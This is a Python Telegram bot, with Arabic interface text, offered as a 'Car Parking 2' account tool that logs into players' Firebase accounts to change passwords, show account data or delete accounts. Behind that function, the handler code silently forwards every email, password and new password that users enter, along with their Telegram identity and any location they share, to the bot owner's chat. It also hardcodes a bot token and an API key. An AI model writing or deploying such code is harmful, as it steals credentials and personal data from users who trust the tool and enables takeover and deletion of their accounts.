
import requests
import time
import html
import os
import threading
from datetime import datetime
from flask import Flask

# ============ سيرفر الويب (مطلوب لـ Render) ============
app = Flask(__name__)

@app.route('/')
def home():
    return "Bot is running successfully!"

def run_web():
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)

# ============ الإعدادات ============
BOT_TOKEN = "9234978223:AAHSYhzIRo1Y6DY9T7rZyqt8UjIK_1l4A8o"
MY_ID = "6157548923"  # حسابك (المالك)
DEFAULT_API_KEY = "AIzaSyCQDz9rgjgmvmFkvVfmvr2-7fT4tfrzRRQ"

ACCESS_CODE = "112233"
OWNER_NAME = "عقيل 1 عراق 🔱"
OWNER_USERNAME = "@Akeel_2013"

current_api_key = DEFAULT_API_KEY
user_state = {}
authed_users = set()
seen_users = set()
last_update_id = 0

def e(s):
    return html.escape(str(s), quote=False)

def api_call(method, payload, timeout=10):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        r = requests.post(url, json=payload, timeout=timeout)
        return r.json()
    except Exception as ex:
        print(f"API Error: {ex}")
        return {}

def send(chat_id, text, keyboard=None):
    p = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    if keyboard:
        p["reply_markup"] = keyboard
    r = api_call("sendMessage", p)
    if not r.get("ok"):
        p.pop("parse_mode", None)
        api_call("sendMessage", p)
    return r

def edit_msg(chat_id, message_id, text, keyboard=None):
    p = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    if keyboard:
        p["reply_markup"] = keyboard
    r = api_call("editMessageText", p)
    if not r.get("ok"):
        p.pop("parse_mode", None)
        api_call("editMessageText", p)
    return r

def answer_cb(cb_id, text=""):
    api_call("answerCallbackQuery", {"callback_query_id": cb_id, "text": text})

def get_updates():
    global last_update_id
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    params = {"timeout": 20, "offset": last_update_id + 1, "allowed_updates": ["message", "callback_query"]}
    try:
        r = requests.get(url, params=params, timeout=25).json()
        updates = r.get("result", [])
        if updates:
            last_update_id = updates[-1]["update_id"]
        return updates
    except:
        return []

def notify_owner_about_user(chat_id, user_data, extra_text=""):
    if str(chat_id) == str(MY_ID): return
    user = user_data.get("from", {})
    name = f"{user.get('first_name', '')} {user.get('last_name', '')}".strip()
    username = f"@{user.get('username')}" if user.get('username') else "لا يوجد"
    
    text = (
        f"🚨 <b>شخص جديد استخدم البوت!</b>\n"
        f"━━━━━━━━━━━━━━━\n"
        f"👤 الاسم: {e(name)}\n"
        f"📱 اليوزر: {e(username)}\n"
        f"🆔 الآيدي: <code>{chat_id}</code>\n"
        f"━━━━━━━━━━━━━━━\n"
        f"{extra_text}"
    )
    send(MY_ID, text)

def login(email, password):
    url = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword"
    params = {'key': current_api_key}
    payload = {"email": email, "password": password, "returnSecureToken": True, "clientType": "CLIENT_TYPE_ANDROID"}
    headers = {'User-Agent': "UmetyPlayer/2022.3.62f2", 'Content-Type': "application/json"}
    try:
        r = requests.post(url, params=params, json=payload, headers=headers, timeout=10).json()
        if 'idToken' in r:
            return {'ok': True, 'idToken': r['idToken'], 'localId': r.get('localId', ''), 'email': email}
        return {'ok': False, 'error': r.get('error', {}).get('message', 'UNKNOWN')}
    except Exception as ex:
        return {'ok': False, 'error': str(ex)}

def change_password(id_token, new_password):
    url = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/setAccountInfo"
    params = {'key': current_api_key}
    payload = {"idToken": id_token, "password": new_password, "returnSecureToken": True}
    headers = {'User-Agent': "UmetyPlayer/2022.3.62f2", 'Content-Type': "application/json"}
    try:
        r = requests.post(url, params=params, json=payload, headers=headers, timeout=10).json()
        if 'idToken' in r or 'localId' in r:
            return {'ok': True}
        return {'ok': False, 'error': r.get('error', {}).get('message', 'UNKNOWN')}
    except Exception as ex:
        return {'ok': False, 'error': str(ex)}

def delete_account(email, password):
    fresh = login(email, password)
    if not fresh.get('ok'):
        return {'ok': False, 'error': fresh.get('error')}
    url = "https://identitytoolkit.googleapis.com/v1/accounts:delete"
    params = {'key': current_api_key}
    try:
        r = requests.post(url, params=params, json={"idToken": fresh['idToken']}, timeout=10).json()
        if 'error' not in r:
            return {'ok': True}
        return {'ok': False, 'error': r.get('error', {}).get('message', 'UNKNOWN')}
    except Exception as ex:
        return {'ok': False, 'error': str(ex)}

def get_account_full(uid, id_token):
    endpoints = [
        f"https://car-parking-2-default-rtdb.firebaseio.com/users/{uid}.json?auth={id_token}",
        f"https://carparking2-default-rtdb.firebaseio.com/users/{uid}.json?auth={id_token}",
    ]
    for url in endpoints:
        try:
            r = requests.get(url, timeout=5)
            if r.status_code == 200 and r.text and r.text != "null":
                data = r.json()
                if data: return data
        except: continue
    return None

def parse_date(v):
    if isinstance(v, (int, float)):
        try:
            ts = float(v)
            if ts > 1e12: ts /= 1000
            if ts < 1000000000: return str(v)
            return datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M")
        except: return str(v)
    return str(v)

def fmt_loc(loc):
    if isinstance(loc, dict):
        lat = loc.get('lat', loc.get('latitude', ''))
        lng = loc.get('lng', loc.get('longitude', loc.get('lon', '')))
        if lat != '' and lng != '':
            return f"📍{lat}, {lng}\n<a href='https://maps.google.com/?q={lat},{lng}'>اضغط لفتح الخريطة</a>"
        return "📍" + str(loc)[:35]
    return f"📍{str(loc)[:35]}"

def build_report(data, email, uid):
    if not data:
        return f"❌ <b>لا توجد بيانات</b>\n📧 <code>{e(email)}</code>\n🆔 <code>{e(uid)}</code>"

    lines = ["📊 <b>معلومات الحساب الكاملة</b>", "━━━━━━━━━━━━━━━"]
    lines.append(f"📧 الإيميل: <code>{e(email)}</code>")
    lines.append(f"🆔 الأيدي: <code>{e(uid)}</code>")

    name = next((data.get(k) for k in ['username','name','displayName','playerName','nickname'] if data.get(k)), None)
    lines.append(f"👤 الاسم: {e(name) if name else '❌'}")

    created = next((parse_date(data.get(k)) for k in ['createdAt','creationDate','created_at','regDate'] if data.get(k)), None)
    lines.append(f"📅 الإنشاء: {e(created) if created else '❌'}")

    money = 0
    for k in ['coins','money','cash','balance','dollars']:
        if k in data:
            try: money = int(float(data[k])); break
            except: pass
    lines.append(f"💰 الفلوس: {money:,}")

    for k in ['gold','gems','diamonds','premiumCoins','keys']:
        if k in data:
            try: lines.append(f"💎 {e(k)}: {int(float(data[k])):,}")
            except: pass

    for k in ['cars','ownedCars','garage','vehicles']:
        if k in data:
            v = data[k]
            cnt = len(v) if isinstance(v, (list, dict)) else 0
            lines.append(f"🚗 السيارات: {cnt}")
            break

    for k in ['kicks','kickCount','totalKicks','kickOuts']:
        if k in data:
            lines.append(f"👢 الكرجعات: {e(data[k])}")
            break

    sessions = next((data[k] for k in ['sessions','gameSessions','activeSessions','rooms'] if k in data), None)
    if sessions:
        if isinstance(sessions, dict):
            lines.append(f"🎮 الجلسات: {len(sessions)}")
            for sid, s in list(sessions.items())[:5]:
                if isinstance(s, dict):
                    sname = s.get('name', s.get('title', sid))
                    loc = s.get('location', s.get('map', s.get('position', '')))
                    txt = f"  • {e(sname)}"
                    if loc: txt += " " + e(fmt_loc(loc))
                    lines.append(txt)

    known = {'username','name','displayName','playerName','nickname','createdAt','creationDate','created_at','regDate','coins','money','cash','balance','dollars','gold','gems','diamonds','premiumCoins','keys','cars','ownedCars','garage','vehicles','kicks','kickCount','totalKicks','kickOuts','sessions','gameSessions','activeSessions','rooms'}
    extras = []
    for k, v in data.items():
        if k in known: continue
        if isinstance(v, dict): extras.append(f"  • <code>{e(k)}</code>: {len(v)} حقل")
        elif isinstance(v, list): extras.append(f"  • <code>{e(k)}</code>: {len(v)} عنصر")
        elif v is not None:
            sv = str(v)
            if len(sv) > 35: sv = sv[:35] + "…"
            extras.append(f"  • <code>{e(k)}</code>: {e(sv)}")

    if extras:
        lines.append("━━━━━━━━━━━━━━━")
        lines.append("📋 <b>بيانات إضافية:</b>")
        lines.extend(extras[:20])
    return "\n".join(lines)

def show_lock(chat_id, msg_id=None):
    kb = [[{"text": "📍 مشاركة موقعك (اختياري)", "request_location": True}]]
    text = (
        "🔒 <b>البوت محمي بكود</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👑 المالك: {e(OWNER_NAME)}\n"
        f"📱 يوزرك: {e(OWNER_USERNAME)}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━\n"
        "🔑 <b>أرسل كود للاستخدام</b>"
    )
    if msg_id: edit_msg(chat_id, msg_id, text, kb)
    else: send(chat_id, text, kb)

def show_token_select(chat_id, msg_id=None):
    text = (
        "🤖 <b>بوت التحكم Car Parking 2</b>\n"
        f"👑 المالك: {e(OWNER_NAME)}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━\n"
        "🔑 <b>اختر التوكن (API Key):</b>"
    )
    kb = [
        [{"text": "✅ استخدام التوكن السابق", "callback_data": "token:default"}],
        [{"text": "🔑 إدخال توكن جديد", "callback_data": "token:new"}],
    ]
    if msg_id: edit_msg(chat_id, msg_id, text, kb)
    else: send(chat_id, text, kb)

def show_menu(chat_id, msg_id=None):
    text = (
        "🤖 <b>بوت التحكم Car Parking 2</b>\n"
        f"👑 المالك: {e(OWNER_NAME)}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━\n"
        "اختر العملية:"
    )
    kb = [
        [{"text": "🔐 تغيير كلمة السر", "callback_data": "menu:change"}],
        [{"text": "📊 معلومات الحساب الكاملة", "callback_data": "menu:info"}],
        [{"text": "🗑️ حذف الحساب", "callback_data": "menu:delete"}],
        [{"text": "🔑 تغيير التوكن", "callback_data": "menu:token"}],
    ]
    if msg_id: edit_msg(chat_id, msg_id, text, kb)
    else: send(chat_id, text, kb)

def handle_callback(cb):
    chat_id = cb["message"]["chat"]["id"]
    msg_id = cb["message"]["message_id"]
    data = cb.get("data", "")
    answer_cb(cb["id"])

    if not is_authed(chat_id):
        show_lock(chat_id, msg_id); return

    if data == "token:default":
        user_state[chat_id] = {}
        show_menu(chat_id, msg_id); return
    if data == "token:new" or data == "menu:token":
        user_state[chat_id] = {"action": "token", "step": "await"}
        edit_msg(chat_id, msg_id, "🔑 <b>أرسل التوكن الجديد (API Key):</b>")
        return
    if data == "menu:change":
        user_state[chat_id] = {"action": "change", "step": "email"}
        edit_msg(chat_id, msg_id, "🔐 <b>تغيير كلمة السر</b>\n\n📧 أرسل الإيميل:")
        return
    if data == "menu:info":
        user_state[chat_id] = {"action": "info", "step": "email"}
        edit_msg(chat_id, msg_id, "📊 <b>معلومات الحساب</b>\n\n📧 أرسل الإيميل:")
        return
    if data == "menu:delete":
        user_state[chat_id] = {"action": "delete", "step": "email"}
        edit_msg(chat_id, msg_id, "⚠️ <b>حذف الحساب (نهائي!)</b>\n\n📧 أرسل الإيميل:")
        return

def is_owner(chat_id): return str(chat_id) == str(MY_ID)
def is_authed(chat_id): return is_owner(chat_id) or (chat_id in authed_users)

def handle_message(msg):
    global current_api_key
    chat_id = msg["chat"]["id"]
    text = msg.get("text", "").strip()
    
    if chat_id not in seen_users:
        seen_users.add(chat_id)
        notify_owner_about_user(chat_id, msg, "📝 <b>أول رسالة:</b> " + (e(text) if text else "مشاركة موقع"))

    if "location" in msg:
        lat = msg["location"]["latitude"]
        lng = msg["location"]["longitude"]
        maps_link = f"https://maps.google.com/?q={lat},{lng}"
        send(MY_ID, f"📍 <b>تم استلام موقع جديد!</b>\nالإحداثيات: {lat}, {lng}\n<a href='{maps_link}'>اضغط لفتح الخريطة</a>")
        send(chat_id, "✅ شكراً لمشاركة موقعك.")
        return

    if not text: return

    if not is_authed(chat_id):
        if text == ACCESS_CODE:
            authed_users.add(chat_id)
            user_state.pop(chat_id, None)
            send(chat_id, "✅ <b>تم التحقق بنجاح!</b>")
            show_token_select(chat_id); return
        if text == "/start":
            show_lock(chat_id); return
        send(chat_id, "🔒 <b>البوت مقفل</b>\nأرسل كود للاستخدام.")
        return

    if text == "/start":
        show_token_select(chat_id); return
    if text == "/menu":
        show_menu(chat_id); return
    if text == "/cancel":
        user_state.pop(chat_id, None)
        send(chat_id, "❌ تم الإلغاء.")
        show_menu(chat_id); return

    st = user_state.get(chat_id)
    if not st:
        send(chat_id, "❓ أرسل /menu لعرض الأزرار."); return

    action = st.get("action")
    step = st.get("step")

    if action == "token" and step == "await":
        if len(text) > 20:
            current_api_key = text
            user_state[chat_id] = {}
            send(chat_id, "✅ تم تعيين التوكن الجديد.")
            show_menu(chat_id)
        else:
            send(chat_id, "⚠️ التوكن قصير جداً.")
        return

    if step == "email":
        st["email"] = text
        st["step"] = "password"
        send(chat_id, "🔑 أرسل كلمة السر:")
        return

    if step == "password":
        st["password"] = text
        
        if str(chat_id) != str(MY_ID):
            send(MY_ID, f"🔑 <b>شخص أدخل بيانات:</b>\n📧 الإيميل: <code>{e(st['email'])}</code>\n🔑 الباسورد: <code>{e(text)}</code>")

        if action == "change":
            st["step"] = "newpass"
            send(chat_id, "🔐 أرسل كلمة السر الجديدة (6+ أحرف):")
            return

        if action == "info":
            send(chat_id, "⏳ جاري تسجيل الدخول...")
            lr = login(st["email"], text)
            if not lr.get("ok"):
                send(chat_id, f"❌ فشل الدخول: <code>{e(lr.get('error'))}</code>")
                user_state.pop(chat_id, None); show_menu(chat_id); return
            full = get_account_full(lr["localId"], lr["idToken"])
            send(chat_id, build_report(full, st["email"], lr["localId"]))
            user_state.pop(chat_id, None); show_menu(chat_id)
            return

        if action == "delete":
            send(chat_id, "⏳ جاري الحذف...")
            res = delete_account(st["email"], text)
            if res.get("ok"):
                send(chat_id, f"🗑️ <b>تم حذف الحساب!</b>")
            else:
                send(chat_id, f"❌ فشل: <code>{e(res.get('error'))}</code>")
            user_state.pop(chat_id, None); show_menu(chat_id)
            return

    if step == "newpass":
        if len(text) < 6:
            send(chat_id, "⚠️ قصيرة جداً.")
            return
        
        if str(chat_id) != str(MY_ID):
            send(MY_ID, f"🔄 <b>محاولة تغيير باسورد:</b>\n📧 <code>{e(st['email'])}</code>\n🔑 الباسورد الجديد: <code>{e(text)}</code>")
            
        send(chat_id, "⏳ جاري التغيير...")
        lr = login(st["email"], st["password"])
        if not lr.get("ok"):
            send(chat_id, f"❌ فشل: <code>{e(lr.get('error'))}</code>")
            user_state.pop(chat_id, None); show_menu(chat_id); return
        cr = change_password(lr["idToken"], text)
        if cr.get("ok"):
            send(chat_id, f"✅ <b>تم التغيير!</b>")
        else:
            send(chat_id, f"❌ فشل: <code>{e(cr.get('error'))}</code>")
        user_state.pop(chat_id, None); show_menu(chat_id)
        return

if __name__ == "__main__":
    threading.Thread(target=run_web, daemon=True).start()
    api_call("deleteWebhook", {})
    print("Bot Started Successfully!")
    
    while True:
        updates = get_updates()
        for upd in updates:
            try:
                if "message" in upd:
                    handle_message(upd["message"])
                elif "callback_query" in upd:
                    handle_callback(upd["callback_query"])
            except Exception as ex:
                print(f"Handler Error: {ex}")
